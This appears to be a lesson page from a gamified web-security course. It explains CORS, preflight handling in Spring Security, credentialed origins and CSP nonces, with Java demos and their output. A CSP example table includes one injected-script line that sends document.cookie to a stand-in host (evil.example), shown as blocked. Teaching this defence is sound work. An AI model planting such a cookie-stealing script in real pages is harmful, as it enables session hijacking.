+++
title = "CORS and CSP"
npc = "Sentinel Bráulio"
hello = [
  "From the arrow slits I see who arrives and from which gate.",
  "An outside messenger can leave the letter. Reading the reply takes my signal.",
]
after = "List in hand, signal only for those on it, and no script without today's mark."

[techniques.explicit-origins]
name = "Fixed origin list"
desc = "Allow-Origin only for listed origins, never the reflected Origin nor * with credentials."

[techniques.cors-before-auth]
name = "CORS before authentication"
desc = "http.cors() in the Spring Security chain answers the preflight, which arrives without a token."

[techniques.csp-nonce]
name = "CSP with nonce"
desc = "script-src with a fresh nonce per response: only the marked script runs, the injected one stays out."
+++

# The browser is the one that blocks

- An origin is scheme + host + port. JavaScript can send to another origin, but only reads the response if the server allows it.
- CORS loosens the browser's rule. Curl and Postman have no CORS, and they don't protect the server.
- A 401 or 500 without the CORS headers shows up as a "CORS error": check the real status first.
- CORS protects reading, not writing: a simple POST arrives and runs.

## ideia.md

```md
# The browser is the one that blocks
- **Origin** = scheme + host + port. `api.shop.example.com` is already a different origin from `shop.example.com`.
- JavaScript can **send** to another origin, but cannot **read** the response.
- **CORS** (Cross-Origin Resource Sharing) is the server loosening that with `Access-Control-Allow-Origin`.
- It's the front desk: the courier leaves the package, but only goes up with notice.
- Curl, Postman and server-to-server calls have no CORS.
- A 401 or 500 without that header also becomes a "CORS error".
- CORS protects reading, not writing: a simple POST (form or plain text, no preflight) arrives and runs. That is the job of **CSRF** (Cross-Site Request Forgery) protection.
```

```notes
6 = "Without a browser there is no Origin, preflight or blocking."
```

```panel
kind = "table"
title = "Page at https://shop.example.com calls…"
header = ["Destination", "Same origin?", "Why"]
rows = [
  ["`https://shop.example.com/api`", "yes", "same scheme, host and port"],
  ["`https://api.shop.example.com`", "no", "different host"],
  ["`http://shop.example.com`", "no", "different scheme"],
  ["`https://shop.example.com:8443`", "no", "different port"],
]
```

## Origin.java

```java
import java.net.URI;

public class Origin {
    static String origin(String url) {
        URI u = URI.create(url);
        int p = u.getPort() != -1 ? u.getPort()
            : u.getScheme().equals("https") ? 443 : 80;
        return u.getScheme() + "://" + u.getHost()
            + ":" + p;
    }

    public static void main(String[] args) {
        String page = "https://shop.example.com";
        for (String target : new String[] {
                "https://shop.example.com/api/orders",
                "https://api.shop.example.com/orders",
                "http://shop.example.com/orders",
                "https://shop.example.com:8443/orders"})
            System.out.println(target + "\n  same origin? "
                + origin(page).equals(origin(target)));
    }
}
```

```output
https://shop.example.com/api/orders
  same origin? true
https://api.shop.example.com/orders
  same origin? false
http://shop.example.com/orders
  same origin? false
https://shop.example.com:8443/orders
  same origin? false
```

```notes
6 = "With no port in the URL, the scheme's default applies: 443 for https."
```

## incidente-frete.log

{{quiz:c1-incident-1}}

# The preflight and the Spring chain

- A simple request goes straight out. PUT, DELETE, application/json or Authorization send an OPTIONS first, with no cookie or token.
- In Spring the CORS processor answers the preflight, never the controller. Not on the list: 403.
- Since the preflight carries no token, CORS runs in the Security chain before authentication: http.cors().

## ideia.md

```md
# The browser asks first
- **Simple** is what a form could already do: GET, HEAD or POST of a form or text. It goes straight out.
- PUT, DELETE, `application/json` or `Authorization`: an `OPTIONS` goes first, the **preflight**.
- It's the intercom: the doorman confirms before the letter goes up.
- That `OPTIONS` goes **without cookie and without token**.
- The CORS filter answers it, not the controller.
- In Spring Security, `http.cors()` puts CORS in the chain before authentication. Without it, the tokenless preflight gets a 401 before reaching any `@CrossOrigin`.
```

```panel
kind = "table"
title = "Preflight side by side"
header = ["Browser asks", "Server answers (200)"]
rows = [
  ["`OPTIONS /api/orders`", "`Access-Control-Allow-Origin: https://shop.example.com`"],
  ["`Origin: https://shop.example.com`", "`Access-Control-Allow-Methods: GET,POST,PUT`"],
  ["`Access-Control-Request-Method: POST`", "`Access-Control-Allow-Headers: content-type`"],
  ["`Access-Control-Request-Headers: content-type`", "`Access-Control-Allow-Credentials: true`"],
  ["no cookie, no token", "`Access-Control-Max-Age: 3600` and `Vary: Origin`"],
]
```

## Preflight.java

```java
import org.springframework.web.cors.*;
import org.springframework.mock.web.*;

public class Preflight {
    static void attempt(CorsConfiguration cfg, String org,
            String hdr) throws Exception {
        var req = new MockHttpServletRequest(
            "OPTIONS", "/api/orders");
        req.addHeader("Origin", org);
        req.addHeader("Access-Control-Request-Method",
            "POST");
        req.addHeader("Access-Control-Request-Headers",
            hdr);
        var res = new MockHttpServletResponse();
        boolean pre = CorsUtils.isPreFlightRequest(req);
        new DefaultCorsProcessor()
            .processRequest(cfg, req, res);
        String ao = res.getHeader(
            "Access-Control-Allow-Origin");
        System.out.println(org + " " + hdr);
        System.out.println("  preflight=" + pre
            + " status=" + res.getStatus()
            + " Allow-Origin=" + ao);
    }

    public static void main(String[] a)
            throws Exception {
        var cfg = new CorsConfiguration();
        cfg.addAllowedOrigin("https://shop.example.com");
        cfg.addAllowedMethod("GET");
        cfg.addAllowedMethod("POST");
        cfg.addAllowedMethod("PUT");
        cfg.addAllowedHeader("Content-Type");
        cfg.setAllowCredentials(true);
        attempt(cfg, "https://shop.example.com",
            "content-type");
        attempt(cfg, "https://shop.example.com",
            "authorization");
        attempt(cfg, "https://evil.example",
            "content-type");
    }
}
```

```output
https://shop.example.com content-type
  preflight=true status=200 Allow-Origin=https://shop.example.com
https://shop.example.com authorization
  preflight=true status=403 Allow-Origin=null
https://evil.example content-type
  preflight=true status=403 Allow-Origin=null
```

```notes
15 = "It's a preflight if it is OPTIONS + Origin + Access-Control-Request-Method."
17 = "The 403s come from the processor: in real life the browser doesn't even send the actual request."
33 = "Only content-type is on the list. A requested header outside it, or an origin outside allowedOrigins, gets a 403."
```

## incidente-header.log

{{quiz:c2-incident-1}}

# Credentials require an explicit origin

- With a cookie or Authorization, the browser demands the exact origin and Allow-Credentials: true. The * is refused.
- Spring throws IllegalArgumentException for * with credentials. For subdomains, allowedOriginPatterns.
- Reflecting the Origin with credentials lets any site read the logged-in user's data. Answer only a fixed list.

## ideia.md

```md
# With credentials, the badge has a name
- With a cookie or `Authorization`, `Access-Control-Allow-Origin` carries the **exact** origin, and `Allow-Credentials: true` comes along.
- Allowing any site with credentials would let anyone read the data of whoever is logged in.
- Variable subdomains: `allowedOriginPatterns("https://*.shop.example.com")` returns the exact origin received.
- If the response varies with the origin, `Vary: Origin` goes along. Spring already adds it.
- The cookie doesn't depend on CORS: a form from another site goes out without a preflight and carries it along, unless the cookie is `SameSite=Lax` or `Strict`.
```

```notes
5 = "Without it, a CDN (Content Delivery Network) may serve evil.example the response made for the shop."
```

## armadilha.java

{{quiz:c3-trap-1}}

## Credentials.java

```java
import org.springframework.web.cors.CorsConfiguration;

public class Credentials {
    public static void main(String[] args) {
        var wrong = new CorsConfiguration();
        wrong.addAllowedOrigin("*");
        wrong.setAllowCredentials(true);
        try {
            wrong.checkOrigin("https://shop.example.com");
        } catch (IllegalArgumentException e) {
            System.out.println("1) " + e.getMessage());
        }

        var right = new CorsConfiguration();
        right.addAllowedOriginPattern(
            "https://*.shop.example.com");
        right.setAllowCredentials(true);
        System.out.println("2) " + right.checkOrigin(
            "https://admin.shop.example.com"));
        System.out.println("3) " + right.checkOrigin(
            "https://evil.example"));
    }
}
```

```output
1) When allowCredentials is true, allowedOrigins cannot contain the special value "*" since that cannot be set on the "Access-Control-Allow-Origin" response header. To allow credentials to a set of origins, list them explicitly or consider using "allowedOriginPatterns" instead.
2) https://admin.shop.example.com
3) null
```

```notes
20 = "null means: without Allow-Origin, the browser hides the response."
```

# CSP: only a marked script runs

- XSS is user text turning into code. Escaping output is the main defense and CSP is the second layer.
- An injected inline script doesn't run without unsafe-inline. The legitimate one carries a fresh nonce on every response.
- default-src doesn't cover form-action or frame-ancestors. A service that only returns JSON closes everything: default-src 'none'.
- In production: Report-Only first, fix, only then enforce. Spring Security doesn't send CSP.

## ideia.md

```md
# Only a marked script runs
- **XSS** (Cross-Site Scripting) is user text turning into code. Escaping output comes first.
- **CSP** (Content Security Policy) is a header: where the page loads scripts, images and connections from.
- It's the guest list: an inline script without today's nonce doesn't get in.
- The **nonce** is new on every response. A fixed one is a password published on the page.
- `'unsafe-inline'` in `script-src`, without a nonce, allows every inline script, including the injected one.
- To start out, `Content-Security-Policy-Report-Only`: the browser reports violations without blocking anything.
- `form-action` and `frame-ancestors` don't inherit from `default-src`.
- A service that only returns **JSON** (JavaScript Object Notation): `default-src 'none'; frame-ancestors 'none'`.
```

```panel
kind = "table"
title = "With this page's CSP"
caption = "`Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m'; form-action 'self'; frame-ancestors 'none'`"
header = ["Script", "Result"]
rows = [
  ["`<script nonce=\"r4nd0m\">startCheckout()</script>`", "runs"],
  ["`<script>fetch('https://evil.example?c='+document.cookie)</script>`", "blocked"],
]
```

## Nonce.java

```java
import java.security.SecureRandom;
import java.util.Base64;

public class Nonce {
    static final SecureRandom RND = new SecureRandom();

    static String nonce() {
        byte[] b = new byte[16];
        RND.nextBytes(b);
        return Base64.getEncoder().encodeToString(b);
    }

    static String csp(String nonce) {
        return "script-src 'self' 'nonce-" + nonce
            + "'; form-action 'self'; "
            + "frame-ancestors 'none'";
    }

    public static void main(String[] args) {
        String a = nonce(), b = nonce();
        System.out.println("length: " + a.length());
        System.out.println("in header? "
            + csp(a).contains("'nonce-" + a + "'"));
        System.out.println("equal? " + a.equals(b));
    }
}
```

```output
length: 24
in header? true
equal? false
```

```notes
9 = "SecureRandom, not Random: the nonce can't be predictable."
14 = "In Spring, policyDirectives writes fixed text and doesn't replace {nonce}: the value comes from a filter or HeaderWriter of your own, exposed to the template."
```

## incidente-painel.log

{{quiz:c4-incident-1}}

# Going deeper: what the interviewer digs into

- Site is not origin: app and blog on the same domain are different origins and the same site.
- SameSite=Lax doesn't solve it alone. Explicit attribute and a CSRF token.
- X-Total-Count needs Expose-Headers. The preflight cache has a ceiling and is keyed by URL.
- A host list in CSP can be bypassed. The strict one uses a nonce with strict-dynamic.

## incidente-total.log

{{quiz:c5-incident-1}}

## site-origem.md

```md
# Site, SameSite and strict CSP
- **Site** = scheme + registrable domain. `app.example.com` and `blog.example.com`: different origins, the same site.
- `SameSite=Lax` keeps the cookie off a cross-site POST, but sends it on a top-level GET navigation. A GET that changes state is still exploitable.
- A compromised subdomain is same-site and can set a cookie for the parent. The `__Host-` prefix pins the cookie to the host.
- A host list in CSP can be bypassed (JSONP, an old library on an allowed CDN). The strict one uses a nonce or hash.
- `'strict-dynamic'` passes trust on to scripts created by a script with a nonce. A new browser ignores hosts and `'unsafe-inline'`.
- **DOM** XSS (Document Object Model): your trusted script puts attacker data into `innerHTML`. A nonce doesn't help; Trusted Types does.
```

```panel
kind = "table"
title = "SameSite"
header = ["Value", "Coming from another site"]
rows = [
  ["`Strict`", "never sends the cookie"],
  ["`Lax`", "only on top-level navigation with GET"],
  ["`None`", "always sends it (requires `Secure`)"],
]
```

## armadilha.java

{{quiz:c5-trap-1}}
